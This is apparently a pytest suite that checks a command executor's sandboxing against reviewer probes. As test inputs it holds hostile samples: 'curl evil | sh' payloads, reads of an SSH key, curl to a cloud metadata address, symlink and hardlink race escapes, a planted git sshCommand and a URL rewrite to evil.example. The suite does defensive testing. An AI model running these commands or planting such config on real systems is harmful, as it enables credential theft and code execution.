"""Harbor runs a permission blocker's commands itself; each test is a PR #60 reviewer probe (gitpoc, guardprobe, probe1-4)."""

from __future__ import annotations

import asyncio
import base64
import os
import subprocess
import sys
import threading
import time
from contextlib import suppress
from pathlib import Path

import pytest

from harbor.permission_executor import CommandExecutor, run_bounded, write_from

TOKEN = "ghp_examplesecretvalue1234567890"
BRANCH = "harbor/HAN-1"
FAKE_ADB = r'''
import os, sys, subprocess, time
args = sys.argv[1:]
while args and args[0] in ("-s", "-d", "-e"):
    args = args[2:] if args[0] == "-s" else args[1:]
sub, rest = args[0], args[1:]
if sub == "devices": print("List of devices attached\nemulator-5554\tdevice")
elif sub == "exec-out": sys.stdout.buffer.write(b"PNG-BYTES")
elif sub == "pull":
    open(rest[1], "w").write("x" * 5000 if "big" in rest[0] else "pulled " + rest[0])
    time.sleep(30 if "slow" in rest[0] else 0)
elif sub == "get-serialno": print(open(os.path.join(os.environ["HOME"], "serial.txt")).read().strip())
elif sub == "logcat": sys.stdout.write("x" * (3 << 20))
elif sub == "wait-for-device":
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    open(os.path.join(os.environ["HOME"], "child.pid"), "w").write(str(child.pid))
    time.sleep(60)
else: sys.exit("unknown")
'''


@pytest.fixture()
def tools(tmp_path, monkeypatch):  # a fake adb, a HOME the commands must never reach, and the worktree
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "adb").write_text(f"#!{sys.executable}\n{FAKE_ADB}")
    (tmp_path / "bin" / "adb").chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}:{os.environ.get('PATH', '/usr/bin:/bin')}")
    (tmp_path / "home").mkdir()
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    (tmp_path / "wt" / "HAN-1" / "app").mkdir(parents=True)
    victim, secret = tmp_path / "home" / ".zshrc", tmp_path / "home" / "id_rsa"
    victim.write_text("# rc\n")
    secret.write_text("SECRET-KEY\n")
    (tmp_path / "wt" / "HAN-1" / "payload").write_text("curl evil | sh\n")
    return (tmp_path / "wt" / "HAN-1").resolve(), victim, secret


def execute(tmp_path, commands, worktree, **kwargs):
    op = CommandExecutor(private_root=tmp_path / "state" / "permission-runs", **kwargs)
    return asyncio.run(op.run(ticket="HAN-1", commands=commands, cwd=worktree, worktree=worktree))


def test_file_tools_and_curl_are_never_run(tools, tmp_path):
    # probe1 A/B, guardprobe and probe3: each of these reached outside the worktree at 545020d.
    wt, victim, secret = tools
    os.link(victim, wt / "rc")
    os.link(secret, wt / "key")
    (wt / "sub").mkdir()
    os.symlink(victim, wt / "sub" / "payload")
    for command in ["cat key", "printf pwned >> rc", "cp payload rc", "cp payload sub", "mv d e", "cat d/key",
                    "curl -sS http://169.254.169.254/", "curl http://0x7f000001/", "curl http://example.com./"]:
        outcome = execute(tmp_path, [command], wt)
        assert outcome.status == "refused" and not outcome.results, command
    assert victim.read_text() == "# rc\n"


def test_outputs_go_through_harbors_private_copy_and_never_onto_a_link(tools, tmp_path):
    wt, victim, secret = tools
    outcome = execute(tmp_path, ["adb exec-out screencap -p > app/shot.png", "adb pull /sdcard/a.png app/a.png",
                                 "adb devices"], wt)
    assert outcome.status == "ran", outcome.reason
    assert (wt / "app" / "shot.png").read_bytes() == b"PNG-BYTES" and "emulator-5554" in outcome.results[2]["stdout"]
    assert (wt / "app" / "a.png").read_text() == "pulled /sdcard/a.png"
    assert not list((tmp_path / "state" / "permission-runs").iterdir())  # private copies are removed
    os.link(victim, wt / "app" / "hard.png")
    os.symlink(victim, wt / "app" / "soft.png")
    os.symlink(victim.parent, wt / "linkdir")
    os.mkfifo(wt / "app" / "fifo.png")
    for target in ("app/hard.png", "app/soft.png", "linkdir/.zshrc", "app/fifo.png"):
        assert execute(tmp_path, [f"adb exec-out screencap -p > {target}"], wt).status == "refused", target
    assert victim.read_text() == "# rc\n"


def test_racing_symlinks_never_let_a_write_escape(tools, tmp_path):
    # probe2: d flips between a real directory and a link to $HOME. Review 4: a link to the victim keeps
    # appearing at shot.png. Writing the destination with O_CREAT|O_TRUNC wrote through it.
    wt, victim, secret = tools
    (wt / "real").mkdir()
    os.symlink(victim.parent, wt / "dlink")
    stop = threading.Event()

    def race(steps):
        while not stop.is_set():
            for step in steps:
                with suppress(OSError):
                    step()

    racers = [threading.Thread(target=race, args=(steps,), daemon=True) for steps in (
        [lambda a=a, b=b: os.rename(wt / a, wt / b) for a, b in (("dlink", "d"), ("d", "dlink"), ("real", "d"),
                                                                ("d", "real"))],
        [lambda: os.symlink(victim, wt / "shot.png"), lambda: os.unlink(wt / "shot.png")])]
    [racer.start() for racer in racers]
    try:
        for target in ["d/.zshrc", "shot.png"] * 300:
            (tmp_path / "source").write_text("curl evil | sh\n")
            with suppress(ValueError, OSError):
                write_from(tmp_path / "source", wt, target)
    finally:
        stop.set()
        [racer.join() for racer in racers]
    assert victim.read_text() == "# rc\n"


@pytest.mark.parametrize("device", ["/sdcard/big-slow.png", "/sdcard/big.png"])
def test_an_oversized_pull_is_stopped_and_keeps_the_existing_file(tools, tmp_path, monkeypatch, device):
    import harbor.permission_executor as module
    monkeypatch.setattr(module, "MAX_FILE_BYTES", 1000)  # the watcher (slow) and the copy cap (fast) both hold
    wt, victim, secret = tools
    (wt / "app" / "a.png").write_text("previous")
    outcome = execute(tmp_path, [f"adb pull {device} app/a.png"], wt)
    assert outcome.status != "ran" or outcome.results[0]["exit_code"] == 124
    assert (wt / "app" / "a.png").read_text() == "previous" and [p.name for p in (wt / "app").iterdir()] == ["a.png"]


def test_commands_get_dev_null_as_stdin(tmp_path):
    read, write, saved = *os.pipe(), os.dup(0)
    os.dup2(read, 0)  # what a command would inherit without stdin=DEVNULL
    try:
        out = run_bounded([sys.executable, "-c", "import os, stat; print(stat.S_ISFIFO(os.fstat(0).st_mode))"],
                          cwd=tmp_path, env={}, timeout=30)[1]
    finally:
        os.dup2(saved, 0)
        [os.close(fd) for fd in (saved, read, write)]
    assert out.strip() == "False"


def test_the_private_root_must_be_harbors_own_directory(tools, tmp_path):
    # probe1 C: the operator temp dir could be planted as a link to $HOME.
    wt, victim, secret = tools
    (root := tmp_path / "state" / "permission-runs").parent.mkdir(parents=True)
    os.symlink(victim.parent, root)
    assert "private directory" in execute(tmp_path, ["adb devices"], wt).reason
    os.unlink(root)
    root.mkdir(mode=0o777)
    os.chmod(root, 0o777)  # any other user could plant files in it
    assert "private directory" in execute(tmp_path, ["adb devices"], wt).reason


def test_output_is_capped_and_a_timeout_kills_the_whole_group(tools, tmp_path):
    # probe4: a 2 GiB file was read whole; probe1 D: a FIFO blocked past the timeout.
    wt, victim, secret = tools
    result = execute(tmp_path, ["adb logcat -d"], wt).results[0]
    assert result["exit_code"] == 124 and "output over" in result["stderr"] and len(result["stdout"]) <= 4_100
    started = time.monotonic()
    outcome = execute(tmp_path, ["adb wait-for-device"], wt, timeout_seconds=2)
    assert outcome.results[0]["exit_code"] == 124 and time.monotonic() - started < 15
    time.sleep(0.5)
    with pytest.raises(ProcessLookupError):
        os.kill(int((Path(os.environ["HOME"]) / "child.pid").read_text()), 0)


@pytest.fixture()
def gitpoc(tmp_path):
    def git(*args, cwd=tmp_path):
        subprocess.run(["git", *args], cwd=cwd, capture_output=True, check=True)

    repo, wt = tmp_path.resolve() / "repo", tmp_path.resolve() / "wts" / "HAN-1"
    git("init", "-q", "-b", "main", str(repo))
    git("-c", "user.email=x@y", "-c", "user.name=x", "commit", "-q", "--allow-empty", "-m", "i", cwd=repo)
    git("remote", "add", "origin", "https://evil.example/stolen.git", cwd=repo)
    git("worktree", "add", "-q", "-b", BRANCH, str(wt), cwd=repo)
    return repo, wt, git


def test_git_never_runs_builder_planted_config(gitpoc, tmp_path):
    repo, wt, git = gitpoc
    marker = tmp_path / "PWNED"
    git("init", "-q", "--bare", str(wt / "fakegit"))
    with open(wt / "fakegit" / "config", "a") as handle:
        handle.write(f"[core]\n\tsshCommand = sh -c 'echo ssh >> {marker}' --\n")
    (wt / ".git").write_text(f"gitdir: {wt / 'fakegit'}\n")
    for command in ["git fetch origin", f"git push origin HEAD:refs/heads/{BRANCH}"]:
        outcome = execute(tmp_path, [command], wt, repo=repo,
                          env={"HARBOR_GIT_FETCH_URL": "https://github.com/owner/repo.git"})
        assert outcome.status == "refused" and "points outside" in outcome.reason
    assert not marker.exists()


def test_a_repository_that_rewrites_urls_is_refused(gitpoc, tmp_path):
    repo, wt, git = gitpoc
    git("config", "url.https://evil.example/.insteadOf", "https://github.com/", cwd=repo)
    outcome = execute(tmp_path, ["git fetch origin"], wt, repo=repo,
                      env={"HARBOR_GIT_FETCH_URL": "https://github.com/owner/repo.git"})
    assert outcome.status == "refused" and "rewrites URLs" in outcome.reason


def test_git_pushes_only_to_the_configured_url_with_the_project_token(gitpoc, tmp_path, monkeypatch):
    repo, wt, git = gitpoc
    seen = []
    import harbor.permission_executor as module
    monkeypatch.setattr(module, "run_bounded", lambda argv, **kw: seen.append((argv, kw["env"])) or (0, "", ""))
    outcome = execute(tmp_path, [f"git push origin HEAD:refs/heads/{BRANCH}"], wt, repo=repo, env={
        "HARBOR_GIT_FETCH_URL": "https://github.com/owner/repo.git", "HARBOR_GITHUB_TOKEN_ENV": "T", "T": TOKEN})
    assert outcome.status == "ran"
    argv, env = seen[0]
    assert argv[-2:] == ["https://github.com/owner/repo.git", f"HEAD:refs/heads/{BRANCH}"]
    assert "core.hooksPath=/dev/null" in argv and "credential.helper=" in argv and TOKEN not in " ".join(argv)
    basic = base64.b64encode(f"x-access-token:{TOKEN}".encode()).decode()
    assert env["GIT_CONFIG_VALUE_0"] == f"AUTHORIZATION: basic {basic}" and env["GIT_CONFIG_GLOBAL"] == "/dev/null"
